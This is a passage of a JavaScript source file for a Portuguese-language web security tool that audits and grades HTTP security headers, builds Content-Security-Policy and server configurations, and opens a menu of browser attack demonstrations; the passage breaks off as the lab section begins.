/* Proteger · interface: auditor, gerador de configuração, laboratório de ataques e monitor diário */
(function () {
  'use strict';
  var $ = function (s) { return document.querySelector(s); };
  var $$ = function (s) { return Array.prototype.slice.call(document.querySelectorAll(s)); };
  var REDUZ = window.matchMedia && matchMedia('(prefers-reduced-motion: reduce)').matches;
  var STORE = 'centralCiber.proteger.v1';
  var REMOTO = 'https://raw.githubusercontent.com/Maatths/Maatths.github.io/dados-cabecalhos/cabecalhos.json';
  var ICON = { ok: '✓', parcial: '~', falta: '✗', nd: '·' };
  var CORE = { ok: '#34d399', parcial: '#fbbf24', falta: '#f87171' };

  function esc(s) { return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) { return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]; }); }
  function pad(n) { return ('0' + n).slice(-2); }
  function dataBr(iso, hora) { var d = new Date(iso.length <= 10 ? iso + 'T12:00:00Z' : iso); return pad(d.getDate()) + '/' + pad(d.getMonth() + 1) + (hora ? ' ' + pad(d.getHours()) + ':' + pad(d.getMinutes()) : ''); }
  function contar(el, para, ms) {
    var de = typeof el._v === 'number' ? el._v : 0; el._v = para;
    if (REDUZ || de === para) { el.textContent = para; return; }
    var t0 = performance.now(), dur = ms || 800;
    (function q(t) { var p = Math.min(1, (t - t0) / dur), e = 1 - Math.pow(1 - p, 3); el.textContent = Math.round(de + (para - de) * e); if (p < 1) requestAnimationFrame(q); })(t0);
  }
  function larguras(box) { requestAnimationFrame(function () { requestAnimationFrame(function () { box.querySelectorAll('[data-w]').forEach(function (i) { i.style.width = i.getAttribute('data-w'); }); }); }); }
  function toast(titulo, txt, cor, ms) {
    var box = $('#toasts'), t = document.createElement('div');
    t.className = 'toast'; t.style.setProperty('--c', cor || '#34d399'); t.innerHTML = '<b>' + titulo + '</b>' + txt; box.appendChild(t);
    while (box.children.length > 4) box.removeChild(box.firstChild);
    setTimeout(function () { t.classList.add('sai'); setTimeout(function () { t.remove(); }, 320); }, ms || 4500);
  }
  function baixar(nome, txt) { var a = document.createElement('a'); a.href = URL.createObjectURL(new Blob([txt], { type: 'text/plain;charset=utf-8' })); a.download = nome; document.body.appendChild(a); a.click(); setTimeout(function () { URL.revokeObjectURL(a.href); a.remove(); }, 500); }
  function dica(e, html) { var tip = $('#tip'); if (!html) { tip.hidden = true; return; } tip.innerHTML = html; tip.hidden = false; tip.style.left = Math.min(e.clientX + 14, innerWidth - 350) + 'px'; tip.style.top = (e.clientY + 16) + 'px'; }

  var est = { ultima: null };
  try { var s0 = JSON.parse(localStorage.getItem(STORE)); if (s0) est = s0; } catch (e) {}
  function salvar() { try { localStorage.setItem(STORE, JSON.stringify(est)); } catch (e) {} }

  /* =================== dados do monitor =================== */
  var D = null, AV = {}, ULT = 0;
  function avaliarPerfil(p, dia) {
    if (!p || p.erro) return null;
    return PT.avaliar({ h: p.h || [], https: true, http: p.http, tls: p.tls && !p.tls.erro ? p.tls : null, agora: new Date(dia + 'T12:00:00Z') });
  }
  function carregar() {
    var local = /fonte=local/.test(location.search);
    var pega = function (u) { return fetch(u, { cache: 'no-store' }).then(function (r) { if (!r.ok) throw new Error(r.status); return r.json(); }); };
    return (local ? Promise.reject() : pega(REMOTO).then(function (d) { d.fonte = 'auto'; return d; }))
      .catch(function () { return pega('dados/cabecalhos.json?v=1').then(function (d) { d.fonte = 'local'; return d; }); })
      .then(function (d) {
        D = d; ULT = d.historico.length - 1;
        d.sites.forEach(function (s) { AV[s.id] = d.historico.map(function (dia) { var i = dia.s[s.id]; return i == null ? null : avaliarPerfil(d.perfis[i], dia.data); }); });
        return d;
      });
  }
  function perfil(id, k) { var dia = D.historico[k == null ? ULT : k]; return dia && dia.s[id] != null ? D.perfis[dia.s[id]] : null; }
  function site(id) { return D.sites.filter(function (s) { return s.id === id; })[0]; }

  /* =================== 1. Auditor =================== */
  var A = null; // { titulo, host, base:{h,https,http,tls}, virt:{}, fix:{} }
  var R = null, Rreal = null;
  function fichaGrade(g) { return '<span class="g" style="--c:' + PT.COR[g] + '">' + g + '</span>'; }
  function montarFontes() {
    $('#fonteVivo').innerHTML = '<button class="chip-b" data-vivo="1">🌐 Este site, agora</button>';
    $('#fonteEx').innerHTML = PT.EXEMPLOS.map(function (x, i) { return '<button class="chip-b" data-ex="' + i + '" style="animation-delay:' + i * 40 + 'ms">' + esc(x.titulo) + ' <small class="mut">' + x.host + '</small></button>'; }).join('');
    if (!D) { $('#fonteSites').innerHTML = '<span class="mut">Carregando…</span>'; return; }
    $('#fonteSites').innerHTML = D.sites.map(function (s, i) {
      var r = AV[s.id][ULT];
      return '<button class="chip-b" data-site="' + s.id + '"' + (r ? '' : ' disabled title="Sem leitura hoje"') + ' style="animation-delay:' + i * 25 + 'ms">' + (r ? fichaGrade(r.grade) : '<span class="g">–</span>') + esc(s.nome.replace(/ \(.*\)/, '')) + '</button>';
    }).join('');
  }
  document.querySelector('.fontes').addEventListener('click', function (e) {
    var b = e.target.closest('.chip-b'); if (!b || b.disabled) return;
    $$('.fontes .chip-b').forEach(function (x) { x.classList.toggle('sel', x === b); });
    if (b.dataset.site) auditarSite(b.dataset.site);
    else if (b.dataset.ex) { var x = PT.EXEMPLOS[+b.dataset.ex]; $('#colar').value = x.txt; auditarTexto(x.titulo + ' (fictício)', x.host); }
    else if (b.dataset.vivo) auditarVivo();
  });
  function auditarSite(id) {
    var s = site(id), p = perfil(id);
    $('#colar').value = 'HTTP/2 ' + (p.status || 200) + '\n' + (p.h || []).map(function (x) { return x[0] + ': ' + x[1]; }).join('\n');
    iniciar({ titulo: s.nome, host: s.host, fonte: 'Monitor diário · leitura de ' + dataBr(D.historico[ULT].data), base: { h: p.h || [], https: true, http: p.http, tls: p.tls && !p.tls.erro ? p.tls : null } });
    $$('#fonteSites .chip-b').forEach(function (x) { x.classList.toggle('sel', x.dataset.site === id); });
  }
  function auditarTexto(titulo, host) {
    var l = PT.ler($('#colar').value);
    if (!l.h.length) { toast('Nenhum cabeçalho encontrado', 'Cole linhas no formato <code>nome: valor</code>, como a saída de <code>curl -IL</code>.', '#fbbf24'); return; }
    iniciar({ titulo: titulo || 'Cabeçalhos colados', host: host || (l.url || '').replace(/^https?:\/\//, '') || 'site informado', fonte: 'Texto colado · ' + l.h.length + ' cabeçalho(s)' + (l.blocos > 1 ? ' · ' + l.blocos + ' respostas (vale a última)' : ''), base: { h: l.h, https: l.https, http: l.http, tls: null } });
  }
  function auditarVivo() {
    fetch(location.pathname, { cache: 'no-store' }).then(function (r) {
      var h = []; r.headers.forEach(function (v, k) { h.push([k.toLowerCase(), v]); });
      var p = D && location.hostname === 'maatths.github.io' ? perfil('portfolio') : null;
      $('#colar').value = 'HTTP ' + r.status + '\n' + h.map(function (x) { return x[0] + ': ' + x[1]; }).join('\n');
      iniciar({ titulo: 'Este site, agora', host: location.host, fonte: 'Lido ao vivo pelo seu navegador' + (p ? ' · TLS e redirecionamento do monitor' : ''), base: { h: h, https: location.protocol === 'https:', http: p ? p.http : null, tls: p && p.tls && !p.tls.erro ? p.tls : null } });
    }).catch(function () { toast('Não consegui ler', 'O navegador bloqueou a leitura dos cabeçalhos.', '#f87171'); });
  }
  $('#btnAuditar').addEventListener('click', function () { $$('.fontes .chip-b').forEach(function (x) { x.classList.remove('sel'); }); auditarTexto(); });
  $('#btnLimpar').addEventListener('click', function () { $('#colar').value = ''; $('#resAud').hidden = true; A = null; $$('.fontes .chip-b').forEach(function (x) { x.classList.remove('sel'); }); });

  function efetivo(a, tudo) {
    var b = a.base, virt = tudo ? PT.RECOMENDADO : a.virt, fix = tudo ? { https: 1, redir: 1, versao: 1, cookie: 1, tls: 1, cert: 1 } : a.fix;
    var h = b.h.filter(function (x) { return !virt[x[0]] && !(x[0] === 'content-security-policy' && virt['content-security-policy']); });
    if (fix.versao) h = h.filter(function (x) { return ['x-powered-by', 'x-aspnet-version'].indexOf(x[0]) < 0; }).map(function (x) { return x[0] === 'server' ? ['server', x[1].replace(/[\/\s].*$/, '')] : x; });
    if (fix.cookie) h = h.map(function (x) { return x[0] === 'set-cookie' && !/;\s*secure/i.test(x[1]) ? [x[0], x[1] + '; Secure'] : x; });
    Object.keys(virt).forEach(function (k) { h.push([k, virt[k]]); });
    var tls = b.tls; if (fix.tls && tls) tls = { versao: 'TLSv1.3', vence: tls.vence, emissor: tls.emissor };
    if (fix.cert && tls) { var d = new Date(); d.setDate(d.getDate() + 90); tls = { versao: tls.versao, vence: d.toISOString().slice(0, 10), emissor: tls.emissor }; }
    return { h: h, https: fix.https ? true : b.https, http: fix.redir || fix.https ? true : b.http, tls: tls };
  }
  function iniciar(a) { a.virt = {}; a.fix = {}; A = a; Rreal = PT.avaliar(efetivo(A)); renderAud(true); registrar(); }
  function registrar() {
    est.ultima = { titulo: A.titulo, host: A.host, grade: Rreal.grade, nota: Rreal.nota, pr4: Rreal.pr4, pr5: Rreal.pr5, tls: !!A.base.tls, quando: new Date().toISOString() }; salvar(); sugestao();
  }
  function selo(r) {
    var C = 2 * Math.PI * 70, cor = PT.COR[r.grade];
    return '<div class="selo" id="selo" style="--c:' + cor + '"><svg viewBox="0 0 170 170"><circle cx="85" cy="85" r="70" fill="none" stroke="#1f2a3d" stroke-width="12"/><circle class="arco" cx="85" cy="85" r="70" fill="none" stroke="' + cor + '" stroke-width="12" stroke-linecap="round" transform="rotate(-90 85 85)" stroke-dasharray="' + C + '" stroke-dashoffset="' + C + '"/></svg>' +
      '<div class="letra"><span id="letra">' + r.grade + '</span><small><span id="notaN">0</span>/100</small></div></div>';
  }
  function renderAud(animar) {
    var antes = R; R = PT.avaliar(efetivo(A));
    var max = PT.avaliar(efetivo(A, true)), sim = Object.keys(A.virt).length + Object.keys(A.fix).length;
    $('#resAud').hidden = false;
    var box = $('#notaCard'), cor = PT.COR[R.grade];
    if (animar || !$('#selo')) box.innerHTML = selo(R) + '<div id="notaInfo"></div>';
    box.style.setProperty('--c', cor);
    var t = R.tls, fichas = [];
    fichas.push(R.https === false ? '<span class="ficha mau">✗ sem HTTPS</span>' : R.https ? '<span class="ficha ok">✓ HTTPS</span>' : '<span class="ficha">HTTPS ?</span>');
    fichas.push(R.http === true ? '<span class="ficha ok">✓ http → https</span>' : R.http === false ? '<span class="ficha mau">✗ HTTP sem redirecionar</span>' : '<span class="ficha" title="Porta 80 fechada ou não informado">http → https ?</span>');
    fichas.push(t ? '<span class="ficha ' + (/1\.3/.test(t.versao) ? 'ok' : /1\.2/.test(t.versao) ? 'meio' : 'mau') + '">' + esc(t.versao.replace('v', ' ')) + '</span>' : '<span class="ficha" title="Só o coletor diário mede o TLS">TLS não medido</span>');
    if (R.dias != null) fichas.push('<span class="ficha ' + (R.dias < 15 ? 'mau' : R.dias < 30 ? 'meio' : 'ok') + '">certificado: ' + (R.dias < 0 ? 'vencido' : R.dias + ' dias') + (t.emissor ? ' · ' + esc(t.emissor) : '') + '</span>');
    $('#notaInfo').innerHTML = '<h2>' + esc(A.titulo) + (sim ? '<span class="simulado">E SE · simulado</span>' : '') + '</h2><div class="host">' + esc(A.host) + ' · ' + esc(A.fonte) + '</div><div class="fichas">' + fichas.join('') + '</div>' +
      '<div class="ganho">' + (R.nota < max.nota ? 'Com todas as recomendações a nota iria de <b>' + R.grade + ' (' + R.nota + ')</b> para <b>' + max.grade + ' (' + max.nota + ')</b>.' : sim ? 'Com estas mudanças o site chega à nota máxima.' : 'Nada a melhorar nos cabeçalhos avaliados. 👏') + (sim ? ' Nota real: <b style="color:' + PT.COR[Rreal.grade] + '">' + Rreal.grade + ' (' + Rreal.nota + ')</b>.' : '') + '</div>';
    var C = 2 * Math.PI * 70, arco = box.querySelector('.arco'), elL = $("#letra");
    arco.style.stroke = cor; $('#selo').style.setProperty('--c', cor);
    var aplicar = function () { arco.style.strokeDashoffset = C * (1 - R.nota / 100); contar($('#notaN'), R.nota, 1000); elL.textContent = R.grade; };
    if (animar && !REDUZ) setTimeout(aplicar, 150); else aplicar();
    if (antes && !animar && antes.grade !== R.grade) {
      var s = $('#selo'); s.classList.remove('pula'); void s.offsetWidth; s.classList.add('pula');
      var subiu = R.nota > antes.nota; toast(subiu ? '📈 A nota subiu' : '📉 A nota caiu', 'De ' + antes.grade + ' para <b style="display:inline;color:' + PT.COR[R.grade] + '">' + R.grade + '</b> (' + R.nota + ' pontos).', PT.COR[R.grade], 2500);
    }
    renderChecks(animar); renderPen();
  }
  function renderChecks(animar) {
    var real = Rreal.checks;
    $('#checks').innerHTML = R.checks.map(function (c, k) {
      var cor = CORE[c.estado], v = !!A.virt[c.id === 'frame' ? 'x-frame-options' : c.cab], pode = real[k].estado !== 'ok';
      return '<div class="chk' + (animar ? ' entra' : '') + (v ? ' virtual' : '') + '" data-id="' + c.id + '" style="--c:' + cor + ';animation-delay:' + (animar && !REDUZ ? k * 70 : 0) + 'ms">' +
        '<div class="top"><span class="ic">' + ICON[c.estado] + '</span><b>' + esc(c.nome) + '</b><span class="pts">' + c.pts + '/' + c.peso + '</span></div>' +
        '<div class="barra"><i data-w="' + (c.pts / c.peso * 100) + '%"></i></div>' +
        '<div class="val' + (c.valor ? '' : ' vazio') + '" title="' + (c.valor ? 'Clique para ver tudo' : '') + '">' + (c.valor ? esc(PT.nome(c.cab) + ': ' + c.valor) : 'cabeçalho ausente') + '</div>' +
        (c.obs ? '<p>' + esc(c.obs) + '</p>' : '') + '<p class="risco"><b>Protege:</b> ' + esc(c.protege) + (c.estado !== 'ok' ? ' <b>Risco:</b> ' + esc(c.risco) : '') + '</p>' +
        '<div class="pe">' + (pode ? '<label class="sw-t"><input type="checkbox" data-virt="' + c.id + '"' + (v ? ' checked' : '') + '><span></span>E se eu aplicar o recomendado?</label>' : '<span class="mut">✓ Nada a fazer</span>') +
        (c.demo ? '<button class="link-demo" data-demo="' + c.demo + '">Ver o ataque →</button>' : '') + '</div></div>';
    }).join('');
    larguras($('#checks'));
  }
  function renderPen() {
    $('#penal').innerHTML = Rreal.pen.length ? Rreal.pen.map(function (p) {
      var f = !!A.fix[p.id];
      return '<div class="item' + (f ? ' corrigido' : '') + '"><span>' + (p.fatal ? '⛔' : '⚠️') + '</span><div><b>' + esc(p.titulo) + '</b><p>' + esc(p.exp) + '</p><p><b style="font-size:12px">Como corrigir:</b> ' + esc(p.corrige) + '</p>' +
        '<label class="sw-t" style="margin-top:6px"><input type="checkbox" data-fix="' + p.id + '"' + (f ? ' checked' : '') + '><span></span>E se eu corrigir?</label></div><span class="pts">' + (p.fatal ? 'nota F' : p.pts) + '</span></div>';
    }).join('') : '<p class="mut">Nenhuma penalidade. ✓</p>';
    $('#alertas').innerHTML = R.alertas.length ? R.alertas.map(function (a) { return '<div class="item"><span>💡</span><div><b>' + esc(a.titulo) + '</b><p>' + esc(a.exp) + '</p></div><span></span></div>'; }).join('') : '<p class="mut">Nenhum alerta. ✓</p>';
  }
  $('#checks').addEventListener('change', function (e) {
    var id = e.target.dataset.virt; if (!id) return;
    var c = PT.CHECKS.filter(function (x) { return x.id === id; })[0], k = id === 'frame' ? 'x-frame-options' : c.cab;
    if (e.target.checked) A.virt[k] = PT.RECOMENDADO[k]; else delete A.virt[k];
    renderAud(false);
    var card = $('.chk[data-id="' + id + '"]'); if (card) { card.classList.add('brilha'); }
  });
  $('#checks').addEventListener('click', function (e) {
    var v = e.target.closest('.val'); if (v && !v.classList.contains('vazio')) v.classList.toggle('aberto');
    var d = e.target.closest('[data-demo]'); if (d) { abrirAba('lab'); abrirLab(d.dataset.demo); }
  });
  $('#penal').addEventListener('change', function (e) { var id = e.target.dataset.fix; if (!id) return; if (e.target.checked) A.fix[id] = 1; else delete A.fix[id]; renderAud(false); });
  $('#tudoRec').addEventListener('click', function () {
    if (!A) return;
    Rreal.checks.forEach(function (c) { if (c.estado !== 'ok') { var k = c.id === 'frame' ? 'x-frame-options' : c.cab; A.virt[k] = PT.RECOMENDADO[k]; } });
    Rreal.pen.forEach(function (p) { A.fix[p.id] = 1; });
    renderAud(false); $$('.chk.virtual').forEach(function (c, i) { setTimeout(function () { c.classList.add('brilha'); }, i * 90); });
  });
  $('#zerarRec').addEventListener('click', function () { if (!A) return; A.virt = {}; A.fix = {}; renderAud(false); });
  $('#levarGerador').addEventListener('click', function () {
    if (!A) return;
    var h = efetivo(A).h; G.on = {}; G.val = {};
    Object.keys(PT.RECOMENDADO).forEach(function (k) { G.on[k] = true; var r = R.checks.filter(function (c) { return c.cab === k; })[0]; var atual = (h.filter(function (x) { return x[0] === k; })[0] || [])[1]; G.val[k] = r && r.estado === 'ok' && atual && k !== 'content-security-policy' ? atual : PT.RECOMENDADO[k]; });
    var csp = (h.filter(function (x) { return x[0] === 'content-security-policy'; })[0] || [])[1];
    if (csp && PT.csp(csp).forte) cspDeTexto(csp);
    G.origem = A.titulo; renderGerador(); abrirAba('gerador'); toast('⚙️ Gerador preenchido', 'A partir da auditoria de ' + esc(A.titulo) + '.', '#34d399');
  });

  function sugestao() {
    var u = est.ultima, atual = {};
    try { var g = JSON.parse(localStorage.getItem(CC.STORAGE)); if (g && g.respostas) atual = g.respostas; } catch (e) {}
    var resp = function (id) { return typeof atual[id] === 'number' ? 'Sua resposta atual no Governar é <b style="color:var(--text)">' + atual[id] + ' · ' + CC.NIVEIS[atual[id]].nome + '</b>.' : 'Você ainda não respondeu o ' + id + ' no Governar.'; };
    if (!u) { $('#sugestao').innerHTML = '<h3>Sugestão para o Governar</h3><p class="mut">Audite um site para receber a sugestão de nível dos controles PR-4 e PR-5.</p>'; return; }
    $('#sugestao').innerHTML = '<h3 style="margin-bottom:8px">Sugestão para o Governar <span class="mut" style="font-weight:400">· com base em ' + esc(u.titulo) + ' (nota real ' + u.grade + ')</span></h3>' +
      '<div class="sug"><div class="nv">' + u.pr5 + '</div><div style="flex:1;min-width:240px"><b>PR-5 · Configuração segura e atualizações</b><p class="mut" style="margin:4px 0 0">Nota ' + u.nota + ' nos cabeçalhos indica nível <b style="color:var(--text)">' + u.pr5 + ' · ' + CC.NIVEIS[u.pr5].nome + '</b> (3 pede nota A ou A+; 2 pede C ou mais). ' + resp('PR-5') + '</p></div></div>' +
      '<div class="sug"><div class="nv">' + u.pr4 + '</div><div style="flex:1;min-width:240px"><b>PR-4 · Criptografia de dados (em trânsito)</b><p class="mut" style="margin:4px 0 0">HTTPS, HSTS' + (u.tls ? ', TLS e certificado' : ' (TLS não medido em texto colado)') + ' indicam nível <b style="color:var(--text)">' + u.pr4 + ' · ' + CC.NIVEIS[u.pr4].nome + '</b> (3 pede HSTS de 1 ano, TLS 1.2+ medido, certificado em dia e redirecionamento). Criptografia em repouso não é avaliada aqui. ' + resp('PR-4') + '</p></div></div>' +
      '<p class="mut" style="margin:10px 0 0">A sugestão usa a nota real (sem o "e se") e não altera suas respostas. <a href="../governar/#questionario">Abrir o Governar →</a></p>';
  }

  /* =================== 2. Gerador =================== */
  var DIRS = [
    { d: 'default-src', ops: ["'self'", "'none'"] },
    { d: 'script-src', ops: ["'self'", "'nonce-{NONCE}'", "'strict-dynamic'", "'unsafe-inline'", "'unsafe-eval'", 'https:', '*'], perigo: ["'unsafe-inline'", "'unsafe-eval'", 'https:', '*'], extra: 'https://cdn.example' },
    { d: 'style-src', ops: ["'self'", "'unsafe-inline'"], extra: 'https://fonts.example' },
    { d: 'img-src', ops: ["'self'", 'data:', 'https:'] },
    { d: 'connect-src', ops: ["'self'"], extra: 'https://api.example' },
    { d: 'font-src', ops: ["'self'"], extra: '' },
    { d: 'object-src', ops: ["'none'", "'self'"] },
    { d: 'base-uri', ops: ["'self'", "'none'"] },
    { d: 'frame-ancestors', ops: ["'none'", "'self'"] },
    { d: 'form-action', ops: ["'self'"] },
    { d: 'upgrade-insecure-requests', flag: true }
  ];
  var FMTS = [['nginx', 'nginx', 'seguranca.conf'], ['apache', 'Apache', 'htaccess.txt'], ['netlify', 'Netlify / Cloudflare Pages', '_headers'], ['iis', 'IIS', 'web.config'], ['meta', 'HTML (GitHub Pages)', 'meta-seguranca.html']];
  var G = { on: {}, val: {}, csp: {}, extra: {}, ro: false, fmt: 'nginx', esconder: true, origem: null };
  Object.keys(PT.RECOMENDADO).forEach(function (k) { G.on[k] = true; G.val[k] = PT.RECOMENDADO[k]; });
  function cspDeTexto(t) {
    G.csp = {}; G.extra = {};
    var d = PT.csp(t).d;
    DIRS.forEach(function (x) {
      if (!(x.d in d)) return;
      if (x.flag) { G.csp[x.d] = true; return; }
      G.csp[x.d] = d[x.d].filter(function (s) { return x.ops.indexOf(s) >= 0 || (/^'nonce-/.test(s) && x.d === 'script-src'); }).map(function (s) { return /^'nonce-/.test(s) ? "'nonce-{NONCE}'" : s; });
      var ex = d[x.d].filter(function (s) { return x.ops.indexOf(s) < 0 && !/^'nonce-/.test(s); }); if (ex.length) G.extra[x.d] = ex.join(' ');
    });
  }
  cspDeTexto(PT.RECOMENDADO['content-security-policy']);
  function cspTexto() {
    return DIRS.map(function (x) {
      if (x.flag) return G.csp[x.d] ? x.d : '';
      var l = (G.csp[x.d] || []).concat((G.extra[x.d] || '').split(/\s+/).filter(Boolean));
      return l.length ? x.d + ' ' + l.join(' ') : '';
    }).filter(Boolean).join('; ');
  }
  function gerHeaders() {
    var hs = {}; G.val['content-security-policy'] = cspTexto();
    Object.keys(PT.RECOMENDADO).forEach(function (k) { if (G.on[k] && G.val[k].trim()) hs[k === 'content-security-policy' && G.ro ? 'content-security-policy-report-only' : k] = G.val[k].trim(); });
    return hs;
  }
  function renderGerador() {
    $('#gerCabs').innerHTML = Object.keys(PT.RECOMENDADO).map(function (k) {
      var csp = k === 'content-security-policy';
      return '<div class="gcab' + (G.on[k] ? '' : ' off') + '"><label><input type="checkbox" data-on="' + k + '"' + (G.on[k] ? ' checked' : '') + '>' + PT.nome(k) + '</label>' +
        (csp ? '<label class="sw-t" style="justify-self:end"><input type="checkbox" id="cspRo"' + (G.ro ? ' checked' : '') + '><span></span>só testar (Report-Only)</label>' : '<span></span>') +
        '<input type="text" data-val="' + k + '" value="' + esc(csp ? cspTexto() : G.val[k]) + '"' + (csp ? ' readonly title="Monte a CSP abaixo"' : '') + ' spellcheck="false"></div>';
    }).join('') + '<div class="gcab"><label><input type="checkbox" id="esconder"' + (G.esconder ? ' checked' : '') + '>Esconder a versão do servidor</label><span></span></div>';
    $('#cspBuilder').innerHTML = DIRS.map(function (x) {
      if (x.flag) return '<div class="dir"><b>' + x.d + '</b><div class="chips"><button class="op' + (G.csp[x.d] ? ' on' : '') + '" data-dir="' + x.d + '" data-op="flag">' + (G.csp[x.d] ? 'ligado' : 'desligado') + '</button></div></div>';
      var sel = G.csp[x.d] || [];
      return '<div class="dir"><b>' + x.d + '</b><div class="chips">' + x.ops.map(function (o) { return '<button class="op' + (sel.indexOf(o) >= 0 ? ' on' : '') + ((x.perigo || []).indexOf(o) >= 0 ? ' perigo' : '') + '" data-dir="' + x.d + '" data-op="' + esc(o) + '">' + esc(o) + '</button>'; }).join('') + '</div>' +
        (x.extra != null ? '<input type="text" data-extra="' + x.d + '" placeholder="outras origens, ex.: ' + esc(x.extra || 'https://exemplo.example') + '" value="' + esc(G.extra[x.d] || '') + '" spellcheck="false">' : '') + '</div>';
    }).join('');
    $('#formatos').innerHTML = FMTS.map(function (f) { return '<button data-fmt="' + f[0] + '"' + (G.fmt === f[0] ? ' class="sel"' : '') + '>' + f[1] + '</button>'; }).join('');
    atualizarGer(false);
  }
  var gerAnt = null;
  function atualizarGer(pulsar) {
    var hs = gerHeaders(), lista = Object.keys(hs).map(function (k) { return [k, hs[k]]; });
    if (!G.esconder) lista.push(['server', 'Apache/2.4.58'], ['x-powered-by', 'PHP/8.3']);
    var r = PT.avaliar({ h: lista, https: true, http: true, tls: { versao: 'TLSv1.3' } }), cor = PT.COR[r.grade];
    var csp = PT.csp(cspTexto());
    $('#gerNota').style.setProperty('--c', cor);
    $('#gerNota').innerHTML = '<div class="letra" id="gLetra">' + r.grade + '</div><div><b>' + r.nota + '/100 com esta configuração</b><p class="mut" style="margin:3px 0 0">Estimativa supondo HTTPS com redirecionamento e TLS 1.3.' + (G.origem ? ' Ponto de partida: ' + esc(G.origem) + '.' : '') + '</p></div>';
    if (pulsar && gerAnt && gerAnt !== r.grade) { var l = $('#gLetra'); l.classList.add('pula'); }
    gerAnt = r.grade;
    var cspIn = $('[data-val="content-security-policy"]'); if (cspIn) cspIn.value = cspTexto();
    $('#cspAvisos').innerHTML = (G.on['content-security-policy'] ? (csp.avisos.length ? csp.avisos.map(function (a) { return '<div class="aviso">⚠ ' + esc(a) + '</div>'; }).join('') : '<div class="aviso ok">✓ CSP forte: ' + csp.pts + '/25 pontos.</div>') : '<div class="aviso">CSP desligada: a principal defesa contra XSS ficou de fora.</div>') +
      (G.ro && G.on['content-security-policy'] ? '<div class="aviso">Report-Only só registra as violações. Use por alguns dias para descobrir o que quebraria e depois troque para o modo que bloqueia.</div>' : '') +
      (/nonce/.test(cspTexto()) ? '<div class="aviso ok">Troque {NONCE} por um valor aleatório novo a cada resposta e repita-o no atributo nonce de cada &lt;script&gt; seu.</div>' : '');
    var f = FMTS.filter(function (x) { return x[0] === G.fmt; })[0];
    $('#cfg').textContent = PT.config(hs, G.esconder ? ['x-powered-by'] : [], G.fmt);
    $('#cfgNota').textContent = G.fmt === 'meta' ? 'O GitHub Pages não deixa configurar cabeçalhos: por meta só valem CSP (sem frame-ancestors) e Referrer. Para o resto, coloque um CDN como o Cloudflare na frente.' : G.fmt === 'netlify' ? 'Arquivo ' + f[2] + ' na pasta publicada. No Cloudflare (sem Pages), use Regras de transformação de cabeçalhos de resposta com os mesmos valores.' : 'Teste em homologação antes: uma CSP rígida pode bloquear scripts de terceiros que o site usa.';
  }
  $('#gerador').addEventListener('click', function (e) {
    var o = e.target.closest('.op'); if (o) {
      var d = o.dataset.dir, op = o.dataset.op;
      if (op === 'flag') G.csp[d] = !G.csp[d];
      else { var l = G.csp[d] = G.csp[d] || [], i = l.indexOf(op); if (i >= 0) l.splice(i, 1); else { if (op === "'none'") l.length = 0; else { var n = l.indexOf("'none'"); if (n >= 0) l.splice(n, 1); } l.push(op); } }
      renderGerador(); atualizarGer(true); return;
    }
    var f = e.target.closest('[data-fmt]'); if (f) { G.fmt = f.dataset.fmt; $$('#formatos button').forEach(function (b) { b.classList.toggle('sel', b === f); }); atualizarGer(false); }
  });
  $('#gerador').addEventListener('change', function (e) {
    var t = e.target;
    if (t.dataset.on) { G.on[t.dataset.on] = t.checked; t.closest('.gcab').classList.toggle('off', !t.checked); }
    else if (t.id === 'cspRo') G.ro = t.checked;
    else if (t.id === 'esconder') G.esconder = t.checked;
    else return;
    atualizarGer(true);
  });
  $('#gerador').addEventListener('input', function (e) {
    var t = e.target;
    if (t.dataset.val && t.dataset.val !== 'content-security-policy') G.val[t.dataset.val] = t.value;
    else if (t.dataset.extra) G.extra[t.dataset.extra] = t.value;
    else return;
    atualizarGer(true);
  });
  $('#copiarCfg').addEventListener('click', function () { navigator.clipboard.writeText($('#cfg').textContent).then(function () { toast('📋 Copiado', 'Configuração na área de transferência.', '#34d399', 2200); }); });
  $('#baixarCfg').addEventListener('click', function () { baixar(FMTS.filter(function (x) { return x[0] === G.fmt; })[0][2], $('#cfg').textContent); });

  /* =================== 3. Laboratório =================== */
  var LABS = [
    { id: 'xss', ic: '💉', nome: 'Injeção de script (XSS)', sub: 'A CSP de verdade, no seu navegador', cab: 'Content-Security-Policy', tipo: '✅ Demonstração real: a CSP é aplicada pelo seu navegador dentro de um frame isolado.' },
    { id: 'click', ic: '🖱️', nome: 'Clickjacking', sub: 'Um banco invisível sobre um botão', cab: 'X-Frame-Options / frame-ancestors', tipo: '🎭 Simulação visual: o "frame" do banco é desenhado aqui mesmo.' },
    { id: 'hsts', ic: '📶', nome: 'Wi-Fi falso e HTTPS', sub: 'SSL stripping contra HSTS', cab: 'Strict-Transport-Security', tipo: '🎭 Simulação passo a passo.' },
    { id: 'mime', ic: '🖼️', nome: 'Arquivo disfarçado', sub: 'MIME sniffing contra nosniff', cab: 'X-Content-Type-Options', tipo: '🎭 Simulação passo a passo.' },
    { id: 'referer', ic: '🔗', nome: 'Vazamento pelo Referer', sub: 'O que cada política deixa sair', cab: 'Referrer-Policy', tipo: '🧮 Calculado com as regras oficiais de cada política.' }
  ];
  var LAB = null, labTimers = [];
  $('#labMenu').innerHTML = LABS.map(function (l) { return '<button data-lab="' + l.id + '">' + l.ic + ' ' + l.nome + '<small>' + l.sub + '</small></button>'; }).join('');
  $('#labMenu').addEventListener('click', function (e) { var b = e.target.closest('[data-lab]'); if (b) abrirLab(b.dataset.lab); });
  function limparTimers() { labTimers.forEach(clearTimeout); labTimers = []; }
  function depois(ms, fn) { labTimers.push(setTimeout(fn, REDUZ ? 0 : ms)); }
  function abrirLab(id) {
    limparTimers(); LAB = LABS.filter(function (l) { return l.id === id; })[0] || LABS[0];
    $$('#labMenu button').forEach(function (b) { b.classList.toggle('sel', b.dataset.lab === LAB.id); });
    $('#labTitulo').textContent = LAB.ic + ' ' + LAB.nome; $('#labTipo').textContent = LAB.tipo;
    $('#labSub').innerHTML = 'Proteção: <code>' + esc(LAB.cab) + '</code>';
    $('#labRes').innerHTML = ''; protTxt(); MONTA[LAB.id]();
  }
  function protTxt() { var on = $('#labProt').checked; $('#labProtTxt').textContent = on ? 'Proteção ligada' : 'Proteção desligada'; }
  $('#labProt').addEventListener('change', function () { protTxt(); limparTimers(); $('#labRes').innerHTML = ''; MONTA[LAB.id](); });
  $('#labRodar').addEventListener('click', function () { limparTimers(); $('#labRes').innerHTML = ''; RODA[LAB.id]($('#labProt').checked); });
  function resultado(bom, titulo, txt) {
